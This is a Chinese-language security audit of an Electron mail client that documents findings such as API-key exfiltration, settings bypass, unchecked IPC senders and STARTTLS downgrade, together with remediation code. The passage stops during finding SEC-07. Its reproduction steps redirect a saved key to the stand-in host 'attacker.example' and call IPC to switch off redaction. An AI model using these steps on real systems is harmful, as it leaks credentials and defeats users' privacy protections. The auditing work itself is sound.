# Mail Agent 代码安全审查报告

> **历史文档（2026-12-23）**：本报告仅对应当时的审计基线 `0372218`，SEC-01 等多项问题已在后续版本修复或主体修复。当前安全现状请以 [2026-12-28 功能与开发审计报告](dev_project-audit-report-20261228.md) 第 5 节及修复记录为准。

## 文档信息

- 状态：草稿
- 版本：2026.12.23
- 负责人：待指定
- 创建日期：2026-12-23
- 最近更新：2026-12-23
- 评审人：未指定

## 变更记录

| 日期 | 变更内容 | 负责人 |
|------|----------|--------|
| 2026-12-23 | 初版：基于提交 `0372218` 对全部源码、配置与依赖执行安全审查，覆盖认证授权、输入校验、敏感数据、依赖安全、配置安全、网络传输与导出安全，形成 15 项分级发现与修复指引 | 待指定 |

---

## 1. 执行摘要

本次审查按代码安全最佳实践对 Mail Agent 项目（Electron + React + TypeScript + Node.js 主进程 + SQLite）进行了静态扫描与高风险模块人工审查。审查范围包括 `src/` 下 169 个 TS/TSX 文件、配置与构建脚本、`package.json` / `package-lock.json` 依赖及当前生成的 `dist` 产物。

**总体安全结论：存在 1 项严重（Critical）与 5 项高危（High）问题，当前不满足安全发布条件。**

最需要立即处理的风险：

1. **SEC-01（Critical）**：AI 配置测试/模型发现 IPC 允许用调用方传入的 `baseUrl` 覆盖已保存配置，同时从 Vault 读取已保存 API Key 并发送到该地址；任何能调用渲染层 IPC 的代码或用户修改 Base URL 后点击“测试连接”，即可导致 API Key 泄露。
2. **SEC-02（High）**：通用 `settings:set` IPC 可以写入任意 `app_settings` 键，绕过 AI 隐私确认与关闭脱敏的二次确认，直接修改 `redaction_enabled`、`privacyAcceptedAt` 等安全相关设置。
3. **SEC-03（High）**：主进程 IPC 注册未校验发送方 frame / webContents，preload 暴露全部业务通道；一旦渲染层出现 XSS 或加载非预期内容，可调用全部应用能力（包括 SEC-01 的凭据外带链路）。
4. **SEC-04（High）**：本地脱敏未覆盖 Agent 对话与工具结果（`read_messages` / `get_thread`）、语义搜索候选主题等出站内容，与用户已确认的隐私说明不一致；`redactionAttachmentsOnly` 设置无实际消费者。
5. **SEC-05（High）**：生产依赖存在 8 个漏洞（6 high / 2 moderate），其中 `xlsx` 无修复版本；全量依赖含 3 个 critical（开发工具链 Vitest/Vite）。
6. **SEC-06（High）**：IMAP/SMTP 的 `starttls` 模式未强制 STARTTLS，存在降级后明文传输邮箱密码的风险；`security: 'none'` 在 IPC Schema 中仍被允许。

同时确认了若干做得较好的安全基线：SQL 全部参数化、未发现硬编码密钥、`safeStorage` 封装失败即拒绝降级、`contextIsolation` + `sandbox` + `nodeIntegration: false` + CSP 基础配置、DOMPurify 白名单净化、`app://` 协议路径穿越校验、Agent 禁止自动发送/永久删除并要求确认、POP3 `STLS` 失败即中止。这些控制应保留并继续补强。

> 说明：本报告为只读安全审计，不修改业务代码；所有发现均附具体文件位置、风险等级、复现/验证说明与可落地修复代码示例。

---

## 2. 风险汇总统计

### 2.1 严重级别统计

| 等级 | 数量 | 编号 |
|------|------|------|
| Critical（严重） | 1 | SEC-01 |
| High（高危） | 5 | SEC-02、SEC-03、SEC-04、SEC-05、SEC-06 |
| Medium（中危） | 6 | SEC-07、SEC-08、SEC-09、SEC-10、SEC-11、SEC-12 |
| Low（低危） | 3 | SEC-13、SEC-14、SEC-15 |
| **合计** | **15** | — |

### 2.2 安全维度覆盖

| 维度 | 结论 | 主要发现 |
|------|------|----------|
| 认证与授权 | **风险高** | IPC 发送方未鉴权（SEC-03）、通用 settings 绕过授权门禁（SEC-02）、OAuth state 校验缺口（SEC-10）、Agent 动作确认机制本身设计良好（见第 4 节） |
| 输入校验 | **需加强** | zod 覆盖多数 IPC，但缺少长度/大小上限（SEC-09）；通用 `settings:set` 接受任意键值（SEC-02）；SQL 使用参数化，未发现 SQL 注入 |
| 敏感数据处理 | **风险高** | AI Key 可被诱导外带（SEC-01）、脱敏覆盖不全（SEC-04）、远程内容/追踪像素泄露（SEC-07）、隐私说明与实现不一致（SEC-12）、CSV/vCard 导出注入（SEC-08） |
| 依赖安全 | **风险高** | `xlsx`、`nodemailer`、`mailparser` 等生产高危漏洞（SEC-05） |
| 配置与 Electron 安全 | **基础尚可但需收紧** | 窗口隔离/sandbox/协议校验良好；CSP 缺少 `object-src`/`base-uri`/`form-action` 等指令，外部导航策略偏宽（SEC-11）；生产保留 mock 数据与截图逻辑（SEC-14）；初始化失败未 fail-closed（SEC-15） |
| 网络传输安全 | **风险高** | STARTTLS 可降级（SEC-06）、Graph 绝对 nextLink 携带 Bearer（SEC-10）、任意 http(s) 外链自动打开（SEC-11） |
| 文件与导出安全 | **需加强** | 联系人 CSV 公式注入与 vCard 属性注入（SEC-08）；附件解析缺资源限制且拟在主进程执行（SEC-09）；POP3 命令参数未过滤 CRLF（SEC-13） |
| 供应链与发布安全 | **需治理** | 无 CI 安全门禁，lockfile 存在但漏洞未修（SEC-05）；生产包包含原型 mock 数据（SEC-14） |

### 2.3 审查方法与已确认的安全基线

**审查方法**

- 全量静态模式扫描：`dangerouslySetInnerHTML` / `innerHTML` / `eval` / `new Function` / `window.open` / `shell.openExternal` / `child_process` / 文件读写 / `localStorage` / `postMessage` / 网络请求 / TLS 配置 / 动态 SQL / `z.any` / 硬编码密钥特征。
- 高风险模块逐行审查：Electron 主进程与窗口选项、preload、IPC 注册与全部 schema、Vault、AI Provider 与网关、Agent 运行时/工具/动作、HTML 净化与阅读面板、搜索页、联系人导出、IMAP/SMTP/POP3/Graph/Microsoft OAuth 适配器、附件解析 worker、联系人导入导出。
- 依赖检查：`npm audit --json`、`npm audit --omit=dev --json`、`npm outdated --json`。

**已确认的正向控制（建议保持）**

| 控制 | 位置 | 说明 |
|------|------|------|
| Electron 窗口隔离 | `src/main/windowOptions.ts` | `sandbox: true`、`contextIsolation: true`、`nodeIntegration: false`、`webSecurity: true` |
| Preload 通道白名单 | `src/preload/index.ts:14-36` | 仅允许 `IPC_CHANNELS` 中的通道（但仍需发送方校验，见 SEC-03） |
| 协议路径穿越防护 | `src/main/index.ts:173-189` | `normalize` 后校验文件必须位于 `DIST_DIR` 之下，并校验 host |
| 凭据加密存储 | `src/main/security/vault.ts` | 使用 Electron `safeStorage`；加密不可用时拒绝回退明文（`VaultUnavailableError`） |
| HTML 净化 | `src/renderer/lib/sanitize.ts` | DOMPurify 标签/属性白名单、移除表单/脚本、仅允许 http(s)/mailto 链接并增加 `rel` |
| 远程图片默认阻止 | `src/renderer/components/mail/ReadingPane.tsx:214-218` | 主正文通过 `rewriteRemoteImages(..., { allowRemote: imagesAllowed })` 默认阻止远程图片（但历史/搜索存在绕过，见 SEC-07） |
| Agent 高风险动作限制 | `src/main/services/agent/AgentActionService.ts:28,112-113`、`ToolRegistry.ts:42,485-488` | `send_*`、永久删除列为禁止动作，写操作需用户确认并校验范围（scope） |
| SQL 参数化 | `src/main/services/**`、`src/main/ipc/registerHandlers.ts` | 动态过滤条件使用绑定参数，未发现将用户输入拼接进 SQL 的路径 |
| 密钥保护与无硬编码 | 全仓扫描 | 未发现 `sk-...`、`AKIA...`、私钥等硬编码密钥；`.env.mock` 仅含 `VITE_USE_MOCK=1` |
| POP3 STLS 强制校验 | `src/main/adapters/pop3/Pop3Client.ts:114-124` | 服务器不支持 `STLS` 即中止，TLS 使用 `rejectUnauthorized: true` |
| 安全相关测试 | `tests/unit/` | 存在 `sanitize`、`vault`、`agentActionService`、`toolRegistry`、`pop3Server`、`smtpServer`、`imapAdapter`、`connectivity` 等测试；但未覆盖下列大部分安全回归场景 |

---

## 3. 问题详情

### Critical（严重）

#### SEC-01 已保存的 AI API Key 可被重定向到任意 Base URL（凭据外泄）

- **严重级别**：Critical
- **分类**：敏感数据 / 认证授权 / 网络安全（SSRF / 凭据外带）
- **位置**：
  - `src/main/ipc/registerHandlers.ts:284-299`（`aiTestSchema` / 模型列表 schema 同时接受 `providerId`、`baseUrl`、可选 `apiKey`）
  - `src/main/ipc/registerHandlers.ts:1308-1315`（`ai:providers:test`）与 `1328-1335`（`ai:providers:models`）
  - `src/main/services/ai/providerService.ts:453-458`（`testProviderConnection`）与 `606-612`（`listProviderModels`）
  - `src/main/services/ai/providerService.ts:1041-1056`（`resolveApiKey`：输入未提供 key 时从 Vault 解密已保存 key）
  - `src/main/services/ai/providerService.ts:460-468`、`618-627`（将 `Authorization: Bearer <apiKey>` 发往 `${baseUrl}/models`）
  - `src/main/services/ai/providerService.ts:168-180`（`normalizeBaseUrl` 仅校验 http/https 前缀，不限制主机、协议或地址段）
  - `src/renderer/components/settings/AiSettingsPanel.tsx:482-488`、`553-559`（测试连接/获取模型时会提交当前 `providerId` 与 `baseUrl`）
- **影响（一句话）**：任何可调用该 IPC 的渲染层代码或用户在修改 Base URL 后点击“测试连接/获取模型”，都会让主进程把 Vault 中保存的 API Key 通过 `Authorization` 头发送给攻击者控制的主机。
- **证据与复现**：
  1. 在设置中保存任意 AI 提供商及有效 API Key（Key 存于 Vault，数据库仅存 `secret_ref` 与后四位）。
  2. 以下任一方式：
     - UI 方式：把 Base URL 改为 `https://attacker.example/v1`，API Key 输入框留空，点击“测试连接”——`AiSettingsPanel.tsx:482-488` 会在 `apiKeyValue.trim()` 为空时不带 `apiKey` 字段，仅发送 `{ providerId, baseUrl: 'https://attacker.example/v1', model: ... }`，服务端因此回退读取 Vault 中的已保存 Key。
     - IPC 方式：`invoke('ai:providers:test', { providerId: '<id>', baseUrl: 'https://attacker.example/v1' })`。
  3. `providerService.ts:456-457` 使用 `input.baseUrl` 覆盖已保存地址，同时 `resolveApiKey(input.apiKey, providerRow)` 在 `apiKey` 为空时从 Vault 取出已保存密钥；随后 `467-468` 向 `https://attacker.example/v1/models` 发送 `authorization: Bearer <明文 Key>`。
  4. 同类问题存在于 `ai:providers:models`（`606-614`），且请求体/聊天测试（`487-488`）使用同一 `baseUrl` 与 key。
  5. `normalizeBaseUrl` 允许 `http://`，Key 还可能在明文 HTTP 链路中传输。
- **修复方案**（可直接落地）：
  1. **核心原则：已保存的密钥只能发往保存时绑定的 origin**。当 `providerId` 存在且传入 `baseUrl` 与 `providerRow.base_url` 的 origin 不一致时，必须拒绝使用已保存密钥；或者要求本次调用显式传入 `apiKey`，只用新传入的 Key 测试新地址。
  2. 建议修改 `testProviderConnection` / `listProviderModels`：

```ts
// src/main/services/ai/providerService.ts
private resolveTarget(
  input: { providerId?: string; baseUrl?: string; apiKey?: string },
  opts: { allowStoredKey: boolean },
) {
  const providerRow = input.providerId ? this.getRow(input.providerId) : undefined
  if (input.providerId && !providerRow) throw new ProviderServiceError('not_found', '配置不存在')

  const requestedBaseUrl = normalizeBaseUrl(input.baseUrl ?? providerRow?.base_url ?? '')
  const storedOrigin = providerRow ? new URL(providerRow.base_url).origin : null
  const requestedOrigin = new URL(requestedBaseUrl).origin
  const originChanged = storedOrigin !== null && storedOrigin !== requestedOrigin

  const inlineKey = typeof input.apiKey === 'string' ? input.apiKey.trim() : ''
  if (originChanged && !inlineKey) {
    throw validationError('修改 Base URL 后需重新输入 API Key，不能复用已保存的密钥')
  }
  // 仅当目标 origin 与保存时一致时，才允许从 Vault 读取已保存 Key
  const apiKey = inlineKey || (opts.allowStoredKey && !originChanged ? this.resolveApiKey(undefined, providerRow) : '')
  return { providerRow, baseUrl: requestedBaseUrl, apiKey }
}
```

  3. `normalizeBaseUrl` 增加协议与地址限制：生产环境默认仅允许 `https://`；如必须支持本地模型网关，仅允许明确的 loopback 地址（`localhost` / `127.0.0.1` / `::1`）使用 `http://`，并禁用云元数据地址（`169.254.169.254` 等链路本地地址）与任意内网段；严格校验 `new URL`、禁止用户名密码、路径穿越/查询参数注入。
  4. `ai:providers:test` / `ai:providers:models` 的 IPC schema 改为 discriminated union：`{ providerId }`（仅测试已保存配置）或 `{ baseUrl, apiKey, ... }`（测试新配置），禁止两者任意组合；对 `apiKey` 明确只在“保存/测试新配置”时作为临时请求使用，不写日志。
  5. 前端 `AiSettingsPanel` 在 baseUrl 被修改时清空/要求重新输入 Key，调用 `test`/`models` 不再隐含携带旧 Key。
  6. 补充安全测试：`tests/unit/aiProviderService.test.ts` 增加“已有 provider + 不同 baseUrl + 无 inline key 时必须拒绝且 `fetch` 不得被调用”的断言；断言 `fetch` mock 收到的 `Authorization` 仅发往原 origin。
- **最佳实践依据**：OWASP ASVS V2/V8/V12（凭据不得发送到未授权目标、SSRF 防护、最小暴露）；CWE-200（敏感信息暴露）、CWE-522（凭据保护不足）、CWE-918（SSRF）。

---

### High（高危）

#### SEC-02 通用 `settings:set` 绕过 AI 隐私确认与脱敏门禁

- **严重级别**：High
- **分类**：认证授权 / 输入校验 / 敏感数据
- **位置**：
  - `src/main/ipc/registerHandlers.ts:262-263`（`settingsGetSchema`/`settingsSetSchema` 仅校验 `key` 非空与 `value: z.unknown()`）
  - `src/main/ipc/registerHandlers.ts:1974-1991`（直接读写任意 `app_settings.key`，无白名单/类型校验）
  - `src/main/services/ai/providerService.ts:973-982`（`ai:settings:set` 原本要求 `confirmRedactionOff` 才能关闭脱敏）
  - `src/main/ipc/registerHandlers.ts:1284-1291`（保存 AI Provider 前原本检查隐私接受状态）
  - 安全相关键读取点：`providerService.ts:932-933`、`src/main/services/ai/draftService.ts:521`、`summaryService.ts:1094`、`attachmentExtract.ts:285`、`aiPrivacy.ts:52`
- **证据**：
  - 虽然 `ai:settings:set` 测试覆盖了“关闭脱敏必须 `confirmRedactionOff: true`”，但任何渲染层代码可以直接调用：
    ```js
    await window.mailAgent.invoke('settings:set', { key: 'redaction_enabled', value: false })
    await window.mailAgent.invoke('settings:set', { key: 'redaction_attachments_only', value: true })
    await window.mailAgent.invoke('settings:set', { key: 'attachment_analysis', value: false })
    ```
    直接修改数据库中的安全/隐私开关，不经过二次确认、不写入 `redactionDisabledAt`、不触发关闭附件分析时的缓存清理。
  - 同样可以写入 `ai.privacyAcceptedAt` / `ai.privacyNoticeVersion`（`providerService.ts:937,1000` 实际读写的键）伪造隐私同意状态，从而规避 `ai:providers:save` 的隐私确认检查；也可以写入任意未校验 JSON，导致下游解析异常或配置损坏。
- **影响**：破坏产品“关闭脱敏需二次确认、首次启用 AI 需确认隐私说明、关闭附件分析清理缓存”的安全与隐私承诺；在渲染层被 XSS 利用时，攻击者可静默关闭脱敏后再通过 AI 调用外发邮件内容。
- **修复方案**：
  1. 将 `settings:set` 限制为明确的 UI 偏好白名单（例如 `ui.*`、布局、侧边栏宽度等），并按 key 提供具体 zod schema；拒绝任何未知键。
  2. 明确禁止通用通道写入敏感命名空间：`redaction_*`、`attachment_analysis`、`ai.*`、`privacy*`、安全/更新/备份相关键；这些键只允许通过 `ai:settings:set` 等领域服务通道并经服务层校验与副作用处理。
  3. 最佳做法是移除通用 `settings:set`（或只保留白名单的 typed handler），所有键走独立领域方法：

```ts
const SETTINGS_WRITABLE_PREFIXES = ['ui.'] as const
const settingsSetSchema = z.object({
  key: z.string().min(1).max(120).regex(/^[a-z][a-z0-9_.-]*$/),
  value: z.unknown(),
})
// 在 handler 中：
if (protectedKeys.has(parsed.data.key) || !SETTINGS_WRITABLE_PREFIXES.some((p) => parsed.data.key.startsWith(p))) {
  return { ok: false, code: 'FORBIDDEN', message: '该设置项不允许通过通用设置接口修改' }
}
```

  4. 增加 IPC 级测试：断言 `settings:set` 对 `redaction_enabled`、`redaction_attachments_only`、`attachment_analysis`、`ai.privacyAcceptedAt` 等键返回 `FORBIDDEN`/`VALIDATION_ERROR`，且数据库值不变。
- **最佳实践依据**：OWASP ASVS V4 访问控制（默认拒绝、服务端校验）；CWE-862（缺少授权）、CWE-20（输入校验不当）。

#### SEC-03 IPC 处理器未校验发送方，preload 暴露全部业务通道

- **严重级别**：High
- **分类**：认证授权 / Electron 配置安全
- **位置**：
  - `src/main/ipc/registerHandlers.ts:2009-2016`：`deps.ipcMain.handle(channel, (_event, payload) => handlers[channel](payload))` 忽略 `event`
  - `src/preload/index.ts:14-36`：`contextBridge.exposeInMainWorld('mailAgent', api)`，`invoke` 仅按 `IPC_CHANNELS` 白名单校验，不区分页面/权限
  - 对比：`src/main/windowOptions.ts` 的 `sandbox/contextIsolation/nodeIntegration` 配置正确，但未形成 IPC 授权边界
- **证据**：
  - 所有 channel 注册回调都没有检查 `event.senderFrame.url`、`event.senderFrame` 是否为顶层 frame、`event.sender` 是否为唯一主窗口 `webContents`。
  - 虽然 preload 限制了未登记 channel，但把 79 个业务通道全部暴露给渲染上下文；任何在渲染进程执行的脚本（未来引入的 XSS、第三方富文本/预览组件漏洞、恶意扩展/被篡改的开发服务页面）都可以调用 `ai:providers:*`、`settings:set`、`accounts:*`、`calendar:*` 等全部接口。
  - 开发模式 `will-navigate` 使用前缀判断（见 SEC-11），若加载了不受控的开发地址，同样拥有完整 preload 权限。
- **影响**：从“需要 XSS 才能点击”升级为“一旦渲染层被控，可直接读取/修改本地邮件数据、外带 AI 凭据（SEC-01）、关闭脱敏（SEC-02）”；缺少纵深防御。
- **修复方案**：
  1. 在 `registerHandlers` 中包装统一的 sender 校验（所有通道生效）：

```ts
import type { IpcMainInvokeEvent } from 'electron'

function assertTrustedSender(event: IpcMainInvokeEvent, mainWindow: BrowserWindow | null): void {
  if (!mainWindow || event.sender !== mainWindow.webContents) throw new Error('Untrusted IPC sender')
  const frame = event.senderFrame
  if (!frame || frame.parent !== null) throw new Error('IPC must come from main frame')
  const origin = new URL(frame.url).origin
  const allowedOrigin = devServerOrigin // 生产为 'mail-agent://app' 的实际 origin
  if (origin !== allowedOrigin) throw new Error('Untrusted IPC origin')
}
```

  2. `registerHandlers` 接收主窗口引用（或受控 `getMainWindow()` + 允许 origin 列表），在 handler 入口统一调用；失败返回统一 `FORBIDDEN`，不泄露内部细节。
  3. 按最小权限拆分 preload 暴露面（或将高危能力通过 `webPreferences`/独立窗口/一次性确认令牌隔离）；至少对 `ai:providers:*`、`settings:set`、未来数据清除/备份导入导出等敏感通道增加一次性操作确认或主进程弹窗确认。
  4. 禁止使用 `webviewTag`（保持默认 false）、禁止加载不受控 URL；开发模式使用精确 origin 校验（见 SEC-11）。
  5. 增加测试：伪造非主窗口/非允许 origin 的 `event` 调用应被拒绝；验证 `mainWindow.webContents` 调用正常。
- **最佳实践依据**：Electron Security Checklist — “Validate the sender of all IPC messages”；OWASP ASVS V4；CWE-346（来源验证错误）、CWE-862。

#### SEC-04 AI 本地脱敏未覆盖 Agent 对话/工具结果，隐私说明与实际出站内容不一致

- **严重级别**：High
- **分类**：敏感数据 / 隐私保护
- **位置**：
  - 隐私说明声明：`src/shared/aiPrivacy.ts:47-53`（“发起摘要、起草、标签、语义搜索或对话等任务时……本地脱敏默认开启：发送前将正文、摘要、附件文本与查询中的手机号、身份证号、银行卡号与邮箱地址替换为占位标记”）
  - 已做脱敏的路径：`draftService.ts:578-580,608-610`、`summaryService.ts:1126-1128`、`labelService.ts:855-859`、`semanticSearch.ts:949,962`（查询已脱敏，但候选列表见下）
  - 未覆盖 Agent 路径：`src/main/services/agent/AgentRuntime.ts:694-710`（把系统提示、历史、用户文本直接传给 `gateway.chat`）；`AgentRuntime.ts:178-195`（`cardToCitationSource` 将 `card.snippet` 拼入模型上下文）；`AgentRuntime.ts:678-693`（引用来源直接进入 systemPrompt）
  - 未覆盖工具结果：`src/main/services/agent/ToolRegistry.ts:566-575`（`read_messages` 返回 `query.readMessages(...)` 原始正文/附件文本）、`577-581`（`get_thread` 原始会话内容）
  - 语义搜索候选：`semanticSearch.ts:950-962` 中 `candidateLines` 直接拼接 `item.subject`（未脱敏），与查询一起发给模型
  - Insight 内容：`src/main/services/InsightService.ts:208-212` 将发件人、主题、日期拼入提示词
  - 无效开关：`providerService.ts:933,982` 读写 `redaction_attachments_only`，全仓库检索未发现脱敏服务读取该设置（设置输出项存在但行为无差异）
- **证据/复现**：
  1. 开启默认“本地脱敏”（`redaction_enabled` 为 `true`）。
  2. 在 Agent 对话中要求“总结/读取这封包含手机号和身份证号的邮件”：`read_messages` 工具结果通过 `ToolRegistry.ts:566-575` 返回未脱敏的 `bodyText` / 附件文本；`AgentRuntime.ts:694-710` 把包含工具结果的 messages 直接发送给配置的外部模型，未经过 `redact()`；在无本地 mock 的真实 AI 模式下，模型服务商可收到原始 PII。
  3. 语义搜索重排请求（`semanticSearch.ts:950-962`）中候选主题未脱敏；Insight 请求包含原始发件人/主题（`InsightService.ts:208-212`）。
  4. 关闭/开启 `redaction_attachments_only` 对出站内容没有任何行为差异（无消费者代码）。
- **影响**：用户基于“默认本地脱敏”的隐私说明同意了 AI 功能，但 Agent 对话与工具链会把未脱敏的邮件正文、附件文本与 PII 发送给第三方模型，构成隐私合规风险与信任风险。
- **修复方案**：
  1. **在统一出站边界做脱敏**：在 `ProviderService.gateway` / 统一 `ChatRequest` 构建函数中，对最终 `messages` 做一次集中式 `redact`（除显式标记为已脱敏的内部消息外），在流式响应完成后再 `restore`；避免各业务服务各自实现导致遗漏。
  2. 若业务需要保留某类结构化字段（如主题用于搜索重排），必须在隐私说明中明确列出例外，或对主题/发件人同样脱敏（例如保留领域结构、替换本地部分）。
  3. 对 Agent 工具输出进行统一包装：`ToolRegistry.success(...)` 返回模型前经过 `redactForModel(JSON.stringify(...))`，或由 Runtime 在发请求前递归脱敏所有 `tool` 消息；`cardToCitationSource` 的 snippet、`get_thread`、`read_messages` 必须纳入测试。
  4. 实现 `redactionAttachmentsOnly` 语义（仅对附件文本脱敏）或删除该设置与 UI/契约，避免“有开关无行为”。
  5. 更新测试：在 `tests/unit/aiPrivacy.test.ts` / `redaction.test.ts` 中 mock `gateway.chat`，构造包含手机号/身份证/邮箱的 `read_messages` 工具结果，断言发往 gateway 的 `messages` 仅出现占位符、不包含原始 PII；覆盖 Agent、语义搜索、Insight 三条路径。
  6. 同步更新 `AI_PRIVACY_NOTICE` 文案与版本号，确保测试 `aiPrivacy.test.ts` 同步断言版本与承诺。
- **最佳实践依据**：OWASP Privacy Risks / ASVS V9 数据保护；CWE-359（隐私信息暴露）、CWE-200；数据最小化与知情同意原则。

#### SEC-05 生产依赖存在高危漏洞，`xlsx` 无修复版本

- **严重级别**：High
- **分类**：依赖安全 / 供应链
- **位置**：
  - `package.json:28-39`（`xlsx@^0.18.5`、`mailparser@^3.15.7`、`nodemailer@^7.0.13`、`@azure/msal-node@^3.8.10`、`vitest@^2.1.9`）
  - `package-lock.json`（当前锁定版本）
  - `src/main/services/ai/attachmentExtract.ts:185-230`（动态加载 `xlsx` / `pdf-parse` / `mammoth` 解析不可信邮件附件）
  - `src/main/adapters/smtp/SmtpSender.ts`、`src/main/adapters/connectivity.ts`（使用 nodemailer）
  - `src/main/services/mail/parseTask.ts`（使用 mailparser）
- **证据（本次 `npm audit --json` / `npm audit --omit=dev --json` 实测）**：
  - 全量：**15 个漏洞** — critical 3 / high 7 / moderate 5。
    - Critical：`vitest`（直接，测试工具链）、`vite`（间接，嵌套于 Vitest）、`tinypool`（间接 RCE/原型污染）。
    - High：`xlsx`（直接，无修复版本，Prototype Pollution / ReDoS）、`nodemailer`（直接，多条 SMTP 注入/解析/DoS 公告）、`mailparser`（直接，经 `html-to-text` → `htmlparser2` → `domutils` 的 CPU/嵌套 DoS 链）、`tar`（间接开发依赖）、`domutils` / `html-to-text` / `htmlparser2`。
    - Moderate：`@azure/msal-node`（直接，经 `uuid`）、`uuid`、`esbuild`、`vite-node`、`@vitest/mocker`。
  - 生产依赖：**8 个漏洞**（high 6 / moderate 2，critical 0）：`xlsx`、`nodemailer`、`mailparser`、`domutils`、`html-to-text`、`htmlparser2`、`@azure/msal-node`、`uuid`。
  - `npm outdated --json`：10 个包存在新版本，跨大版本包括 `nodemailer 7.0.13 → 11.1.0`、`@azure/msal-node 3.8.10 → 7.2.5`、`vitest 2.1.9 → 5.1.2`、`imapflow 1.7.8 → 2.15.1`、`node-gyp 12.4.0 → 13.2.0`；`mailparser 3.15.7 → 3.15.9`。
- **影响**：恶意邮件正文可经 `mailparser` 触发解析 DoS；恶意 Excel 附件在接入提取后可通过 `xlsx` 触发原型污染/ReDoS；SMTP 交互存在注入/解析 DoS；开发/CI 工具链存在 critical 级供应链漏洞。
- **复现/验证**：
  ```powershell
  npm audit --json
  npm audit --omit=dev --json
  npm outdated --json
  ```
- **修复方案**：
  1. **立即替换 `xlsx`**：评估迁移到有维护的解析库（如 `exceljs`）或官方维护的分发版本；替换完成前暂停对 `.xlsx` 的自动提取（返回“暂不支持”），不要在主进程直接解析。
  2. 升级 `nodemailer` 至 `11.x` 并回归 `SmtpSender` / `ConnectivityTester` 测试；升级 `mailparser` 至 `3.15.9` 后重新审计，若传递链仍存在则使用 `overrides` 锁定安全子依赖或切换解析实现；升级 `@azure/msal-node` 7.x 并回归 PKCE/令牌缓存测试。
  3. 升级 `vitest` 至 `5.1.2` 及配套 Vite，回归现有 446 条测试；处理 `tar` 间接依赖（升级依赖者/`overrides`）。
  4. 在任何附件解析接入前，为解析器加硬限制：原始字节上限（例如 10–20 MB）、解压/展开行数上限、解析超时、字符上限，并放入 `worker_threads`（设置 `resourceLimits`，超时 `terminate()`），防止主进程事件循环被阻塞或 OOM。
  5. 建立 CI 安全门禁：`npm audit --omit=dev --audit-level=high` 阻断合并；`xlsx` 等无修复项建立书面 waive 记录与到期时间；启用 Dependabot/Renovate 与 lockfile 审查。
- **最佳实践依据**：OWASP Top 10 A06:2021（Vulnerable and Outdated Components）；NIST SSDF PW.4；CWE-1104（使用未维护组件）、CWE-1321（原型污染）、CWE-1333（ReDoS）。

#### SEC-06 STARTTLS 未强制，存在降级为明文传输邮箱密码的风险

- **严重级别**：High
- **分类**：网络传输安全 / 敏感数据
- **位置**：
  - IMAP 连通性探测：`src/main/adapters/connectivity.ts:44-54`（`secure: creds.endpoint.security === 'ssl'`，未设置 `doSTARTTLS`）
  - SMTP 连通性探测：`src/main/adapters/connectivity.ts:63-72`（仅 `secure: ... === 'ssl'`，未设置 `requireTLS`）
  - IMAP 正式适配器：`src/main/adapters/imap/ImapAdapter.ts:165-176`（同上，未设置 `doSTARTTLS`）
  - SMTP 发件适配器：`src/main/adapters/smtp/SmtpSender.ts:25-36`（`secure: ...==='ssl'`；`security==='none'` 时 `ignoreTLS: true`；`starttls` 未设置 `requireTLS: true`）
  - 允许 `none` 的输入定义：`src/main/ipc/registerHandlers.ts:173,202`（`z.enum(['ssl', 'starttls', 'none'])`）
- **证据与原理**：
  - `imapflow` 的 `secure: false` 且未设置 `doSTARTTLS: true` 时，会先以明文连接，若服务器广告 `STARTTLS` 才升级；若中间人剥离 `STARTTLS` 能力，客户端会继续以明文发送 `LOGIN`（用户名/密码）。`connectivity.ts:44-54` 与 `ImapAdapter.ts:165-176` 都未要求强制升级。
  - `nodemailer` 在 `secure: false` 且未设置 `requireTLS: true` 时同样是 opportunistic STARTTLS；服务器不广告 STARTTLS 时会在明文连接上执行 `AUTH PLAIN/LOGIN`，泄露邮箱密码。
  - `SmtpSender.ts:31` 对 `security: 'none'` 直接 `ignoreTLS: true`，意味着明确禁用 TLS 后账号密码将明文传输；IPC schema 允许该值（即使 UI 当前只暴露 SSL/STARTTLS，恶意/被控渲染层仍可保存该配置）。
  - 对照：POP3 路径 `src/main/adapters/pop3/Pop3Client.ts:111-124` 明确发送 `STLS` 并要求成功后才升级，且 `rejectUnauthorized: true`，属于正确实现（可复用其 fail-closed 思路）。
- **复现/验证**：
  - 单元测试或本地假 SMTP 服务器：声明 `STARTTLS` 能力但测试中模拟中间人剥离（或直接不广告 STARTTLS），配置 `security: 'starttls'`；当前 `createNodemailerProbe`/`SmtpSender` 会继续 `AUTH`（可用本地 socket 捕获明文凭证验证）。
  - 对 IMAP 使用 `doSTARTTLS` 缺省值检查：源码 `connectivity.ts:44-54` / `ImapAdapter.ts:165-176` 中无 `doSTARTTLS: true`。
- **修复方案**：
  1. IMAP：

```ts
const flow = new ImapFlow({
  host, port,
  secure: security === 'ssl',
  doSTARTTLS: security === 'starttls', // 强制 STARTTLS，未升级成功则失败
  auth: { user, pass },
  logger: false,
  // 可选：tls: { minVersion: 'TLSv1.2', rejectUnauthorized: true }
})
```

  2. SMTP / Nodemailer：

```ts
nodemailer.createTransport({
  host, port,
  secure: security === 'ssl',
  requireTLS: security === 'starttls', // 关键：强制 TLS，服务器不支持则失败
  ignoreTLS: false,
  tls: { minVersion: 'TLSv1.2', rejectUnauthorized: true },
  // security === 'none' 时应拒绝保存认证账号，或仅在显式二次确认的本地测试模式允许
})
```

  3. 在 `accountSaveSchema` / `accounts:save` / 服务层拒绝 `security: 'none'` 搭配密码认证（或至少强制 UI 二次确认并默认禁用）；同时在 UI 标明 STARTTLS 加密状态与证书失败处理。
  4. 增加测试：使用本地 TLS/明文 socket 验证：
     - `starttls` 且服务器不提供 STARTTLS 时，SMTP 发送/探测必须失败且不出现 `AUTH`/`LOGIN`/`PASS` 明文命令；
     - IMAP `starttls` 未升级成功时拒绝发送 `LOGIN`；
     - `ssl` 证书校验失败时中止（不设置 `rejectUnauthorized: false`）。
- **最佳实践依据**：OWASP ASVS V9/V12 传输层安全；CWE-319（敏感信息明文传输）、CWE-757（安全机制降级）；凭据认证必须 fail-closed。

---

### Medium（中危）

#### SEC-07 搜索预览与历史邮件绕过远程内容阻止/外链确认

- **严重级别**：Medium
- **分类**：配置安全 / 隐私 / 不可信 HTML 处理
- **位置**：
  - 主正文正确策略：`src/renderer/components/mail/ReadingPane.tsx:214-218`（`rewriteRemoteImages(sanitizeMailHtml(rawHtml), { allowRemote: imagesAllowed })`）
  - 历史邮件未做远程图片重写：`ReadingPane.tsx:225-235`（`body: item.bodyHtml ? sanitizeMailHtml(item.bodyHtml) : ...`），渲染于 `ReadingPane.tsx:666-667`（`dangerouslySetInnerHTML={{ __html: item.body }}`）
